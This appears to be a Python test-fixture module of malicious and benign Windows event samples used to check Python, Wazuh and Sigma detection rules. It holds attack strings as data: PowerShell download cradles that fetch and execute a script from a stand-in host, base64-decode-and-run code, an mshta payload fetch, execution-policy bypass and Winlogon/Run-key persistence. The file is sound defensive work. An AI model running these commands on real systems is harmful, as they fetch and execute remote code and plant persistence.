"""True-positive and benign samples shared by the Python, Wazuh and Sigma rule tests.

Each Sample says what every detection layer should do with the same events:
- python: the Python rule that must fire (None: no Python rule may fire)
- wazuh: the final Wazuh rule the offline model must reach for the sample's last event: one of
  our custom rules, a built-in rule (where ours defers to it on purpose), or None (no custom
  rule on the path). Not checked when the Wazuh rule needs history (wazuh_modelled=False).
- sigma: the title of the Sigma rule that must alert (None: no Sigma alert)
"""

from dataclasses import dataclass

from builders import (
    ATTACKER_IP, BOB_SID, C2_IP, DOMAIN_SID, EXPLORER, OTHER_GUID, POWERSHELL, WORKSTATION_IP,
    connection, dns_query, encode, failed_logon, file_created, group_change, logon, process,
    registry_set, script_block, service_4697, service_7045, task_created, task_xml, user_created,
)

from soc_engine.parser import NormalisedEvent

WINWORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
EXCEL = "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"
MSHTA = "C:\\Windows\\System32\\mshta.exe"
CERTUTIL = "C:\\Windows\\System32\\certutil.exe"
CHROME = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
USER_HIVE = f"HKU\\{DOMAIN_SID}-1101"
RUN_KEY = f"{USER_HIVE}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
WINLOGON = "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"
STARTUP = "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"

SIGMA_ENCODED = "PowerShell Started With an Encoded Command"
SIGMA_CRADLE = "PowerShell Download Cradle in the Command Line"
SIGMA_HIDDEN = "PowerShell With a Hidden Window and the Execution Policy Switched Off"
SIGMA_SCRIPT = "PowerShell Script Block Downloads or Decodes Code and Runs It"
SIGMA_OFFICE = "Office Application Starts a Script Interpreter"
SIGMA_TASK = "Suspicious Scheduled Task Created"
SIGMA_AUTOSTART = "Autostart Registry Value Set (Run Keys, Logon Script, Winlogon)"
SIGMA_STARTUP = "File Created in a Startup Folder"
SIGMA_SERVICE_7045 = "Service Installed With a Suspicious Command (System 7045)"
SIGMA_SERVICE_4697 = "Service Installed With a Suspicious Command (Security 4697)"
SIGMA_CONNECTION = "Script Interpreter or Proxy Binary Makes an Outbound Connection"
SIGMA_DNS = "Script Interpreter or Proxy Binary Makes a DNS Query"
SIGMA_GROUP = "Member Added to a Privileged Group"
SIGMA_BRUTE = "Brute Force - Failed Logons for One Account from One Source"
SIGMA_SPRAY = "Password Spray - Failed Logons for Many Accounts from One Source"
SIGMA_SUCCESS = "Successful Logon After a Brute-Force Burst"
SIGMA_SCAN = "Port Scan - One Source Reaches Many Ports on One Destination"
SIGMA_NEW_ADMIN = "New Account Added to a Privileged Group Within an Hour"


@dataclass(frozen=True)
class Sample:
    name: str
    events: tuple[NormalisedEvent, ...]
    python: str | None
    wazuh: int | None
    sigma: str | None
    wazuh_modelled: bool = True

    @property
    def malicious(self) -> bool:
        return self.python is not None


def one(name, event, python, wazuh, sigma) -> Sample:
    return Sample(name, (event,), python, wazuh, sigma)


def ps(command, **kwargs) -> NormalisedEvent:
    return process(0, POWERSHELL, command, **kwargs)


SAMPLES = (
    # ------------------------------------------------ PowerShell command lines (PY-PS-001)
    one("encoded command", ps(f"powershell.exe -NoProfile -EncodedCommand {encode('Write-Output hi')}"),
        "PY-PS-001", 100110, SIGMA_ENCODED),
    one("encoded command, en dash and short form",
        ps(f"powershell.exe \u2013enc {encode('Get-Date')}"), "PY-PS-001", 100110, SIGMA_ENCODED),
    one("encoded command, slash form", ps(f"powershell.exe /e {encode('Get-Date')}"),
        "PY-PS-001", 100110, SIGMA_ENCODED),
    one("download cradle",
        ps("powershell.exe -nop -c \"IEX (New-Object Net.WebClient).DownloadString("
           "'http://198.51.100.7/a.ps1')\""),
        "PY-PS-001", 100111, SIGMA_CRADLE),
    one("hidden window with policy bypass",
        ps("powershell.exe -w hidden -ep bypass -File C:\\Users\\alice\\AppData\\Local\\Temp\\x.ps1"),
        "PY-PS-001", 100112, SIGMA_HIDDEN),
    one("benign: signed-script policy", ps("powershell.exe -ExecutionPolicy RemoteSigned -File C:\\Scripts\\backup.ps1"),
        None, None, None),
    one("benign: hidden window without bypass",
        ps("powershell.exe -WindowStyle Hidden -File \"C:\\Program Files\\Agent\\monitor.ps1\""), None, None, None),
    one("benign: download without running it",
        ps("powershell.exe -Command \"Invoke-WebRequest -Uri https://example.org/f.zip -OutFile C:\\Temp\\f.zip\""),
        None, None, None),
    # ------------------------------------------------ script blocks (PY-PS-002)
    one("script block cradle",
        script_block(0, "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"),
        "PY-PS-002", 100113, SIGMA_SCRIPT),
    one("script block decodes and runs",
        script_block(0, "$b = [Convert]::FromBase64String('SQBFAFgA'); IEX ([Text.Encoding]::Unicode.GetString($b))"),
        "PY-PS-002", 100114, SIGMA_SCRIPT),
    one("benign: script block decodes a certificate",
        script_block(0, "$bytes = [Convert]::FromBase64String($certificate)"), None, None, None),
    # ------------------------------------------------ Office children (PY-PS-003)
    one("Word starts PowerShell", ps("powershell.exe -nop -c whoami", parent_image=WINWORD),
        "PY-PS-003", 100115, SIGMA_OFFICE),
    one("Excel starts mshta", process(0, MSHTA, "mshta.exe http://198.51.100.7/a.hta", parent_image=EXCEL),
        "PY-PS-003", 100115, SIGMA_OFFICE),
    one("benign: Explorer starts PowerShell", ps("powershell.exe -nop -c whoami", parent_image=EXPLORER),
        None, None, None),
    # ------------------------------------------------ scheduled tasks (PY-PERS-001)
    one("task runs PowerShell",
        task_created(0, "\\Updater", task_xml(POWERSHELL, "-nop -c Get-Date")),
        "PY-PERS-001", 100120, SIGMA_TASK),
    one("task runs from AppData",
        task_created(0, "\\OneDriveSync", task_xml("C:\\Users\\alice\\AppData\\Local\\Temp\\sync.exe")),
        "PY-PERS-001", 100121, SIGMA_TASK),
    one("hidden task",
        task_created(0, "\\Maint", task_xml("C:\\Program Files\\Vendor\\maint.exe", hidden=True)),
        "PY-PERS-001", 100122, SIGMA_TASK),
    one("SYSTEM task runs cmd",
        task_created(0, "\\Collector", task_xml("cmd.exe", "/c tasklist > C:\\Windows\\Temp\\out.txt",
                                                user_id="S-1-5-18")),
        "PY-PERS-001", 100123, SIGMA_TASK),
    one("benign: vendor updater task",
        task_created(0, "\\VendorUpdate", task_xml("C:\\Program Files\\Vendor\\updater.exe", "/check")),
        None, None, None),
    # ------------------------------------------------ autostart registry values (PY-PERS-002)
    one("Run key to Program Files", registry_set(0, f"{RUN_KEY}\\Updater", "C:\\Program Files\\Vendor\\updater.exe"),
        "PY-PERS-002", 100124, SIGMA_AUTOSTART),
    one("Run key starts PowerShell", registry_set(0, f"{RUN_KEY}\\Upd", "powershell.exe -w hidden -c Get-Date"),
        "PY-PERS-002", 100127, SIGMA_AUTOSTART),
    one("logon script in Temp",
        registry_set(0, f"{USER_HIVE}\\Environment\\UserInitMprLogonScript",
                     "C:\\Users\\alice\\AppData\\Local\\Temp\\art.bat"),
        "PY-PERS-002", 100127, SIGMA_AUTOSTART),
    one("Winlogon Userinit extended",
        registry_set(0, f"{WINLOGON}\\Userinit", "C:\\Windows\\system32\\userinit.exe,C:\\Users\\Public\\u.exe"),
        "PY-PERS-002", 100127, SIGMA_AUTOSTART),
    one("benign: Winlogon Userinit reset to default",
        registry_set(0, f"{WINLOGON}\\Userinit", "C:\\Windows\\system32\\userinit.exe,"), None, None, None),
    one("benign: UserAssist value",
        registry_set(0, f"{USER_HIVE}\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist\\x", "Binary Data"),
        None, None, None),
    # ------------------------------------------------ Startup folder (PY-PERS-003)
    one("text file in Startup", file_created(0, f"{STARTUP}\\notes.txt"), "PY-PERS-003", 100128, SIGMA_STARTUP),
    one("batch file in Startup", file_created(0, f"{STARTUP}\\update.bat"), "PY-PERS-003", 100129, SIGMA_STARTUP),
    one("benign: desktop.ini in Startup", file_created(0, f"{STARTUP}\\desktop.ini"), None, None, None),
    # ------------------------------------------------ services (PY-PERS-004)
    one("7045 service runs PowerShell via %COMSPEC%",
        service_7045(0, "UpdSvc", "%COMSPEC% /c powershell -nop -w hidden -c Get-Date"),
        "PY-PERS-004", 100130, SIGMA_SERVICE_7045),
    one("4697 service in Users\\Public", service_4697(0, "UpdSvc", "C:\\Users\\Public\\svc.exe"),
        "PY-PERS-004", 100131, SIGMA_SERVICE_4697),
    one("benign: vendor service", service_7045(0, "VendorSvc", "\"C:\\Program Files\\Vendor\\svc.exe\" -service"),
        None, None, None),
    # ------------------------------------------------ interpreter network activity (PY-NET-002)
    one("PowerShell to an internal web server", connection(0, "10.10.10.5", 443),
        "PY-NET-002", 100140, SIGMA_CONNECTION),
    one("PowerShell to an external address", connection(0, C2_IP, 443), "PY-NET-002", 100142, SIGMA_CONNECTION),
    one("certutil to an external address", connection(0, C2_IP, 80, image=CERTUTIL, guid=OTHER_GUID),
        "PY-NET-002", 100142, SIGMA_CONNECTION),
    # Our rule hangs under the built-in PowerShell TCP group, so the built-in LDAP rule wins.
    one("PowerShell LDAP query (built-in 92103 keeps priority)", connection(0, "10.10.10.5", 389),
        "PY-NET-002", 92103, SIGMA_CONNECTION),
    one("PowerShell DNS query", dns_query(0, "updates.example.net"), "PY-NET-002", 100143, SIGMA_DNS),
    one("mshta DNS query", dns_query(0, "a.example.net", image=MSHTA, guid=OTHER_GUID),
        "PY-NET-002", 100144, SIGMA_DNS),
    one("benign: browser to an external address", connection(0, C2_IP, 443, image=CHROME, guid=OTHER_GUID),
        None, None, None),
    one("benign: inbound WinRM to PowerShell",
        connection(0, WORKSTATION_IP, 5985, src_ip="10.10.10.9", initiated=False), None, None, None),
    # ------------------------------------------------ privileged groups (PY-ACCT-001)
    one("user added to Administrators", group_change(0, BOB_SID), "PY-ACCT-001", 100150, SIGMA_GROUP),
    one("NETWORK SERVICE added to Administrators", group_change(0, "S-1-5-20"),
        "PY-ACCT-001", 100151, SIGMA_GROUP),
    one("user added to Domain Admins",
        group_change(0, BOB_SID, group_sid=f"{DOMAIN_SID}-512", group_name="Domain Admins",
                     event_id=4728, group_domain="LAB"),
        "PY-ACCT-001", 100150, SIGMA_GROUP),
    one("benign: user added to Users",
        group_change(0, BOB_SID, group_sid="S-1-5-32-545", group_name="Users"), None, None, None),
    # ------------------------------------------------ need history: Wazuh not modelled
    Sample("brute force", tuple(failed_logon(at) for at in range(0, 50, 10)),
           "PY-AUTH-001", None, SIGMA_BRUTE, wazuh_modelled=False),
    Sample("benign: two typos", tuple(failed_logon(at) for at in (0, 20)),
           None, None, None, wazuh_modelled=False),
    Sample("password spray",
           tuple(failed_logon(at, user=f"user{at}") for at in range(0, 50, 10)),
           "PY-AUTH-002", None, SIGMA_SPRAY, wazuh_modelled=False),
    Sample("success after brute force",
           tuple(failed_logon(at) for at in range(0, 50, 10)) + (logon(60),),
           "PY-AUTH-003", None, SIGMA_SUCCESS, wazuh_modelled=False),
    Sample("port scan",
           tuple(connection(at, WORKSTATION_IP, 1000 + at, image="System", src_ip=ATTACKER_IP,
                            initiated=False, guid=OTHER_GUID) for at in range(15)),
           "PY-NET-003", None, SIGMA_SCAN, wazuh_modelled=False),
    Sample("new account made admin",
           (user_created(0, "helpdesk2", f"{DOMAIN_SID}-1300"), group_change(600, f"{DOMAIN_SID}-1300")),
           "PY-ACCT-002", None, SIGMA_NEW_ADMIN, wazuh_modelled=False),
)

MODELLED_SAMPLES = tuple(sample for sample in SAMPLES if sample.wazuh_modelled)
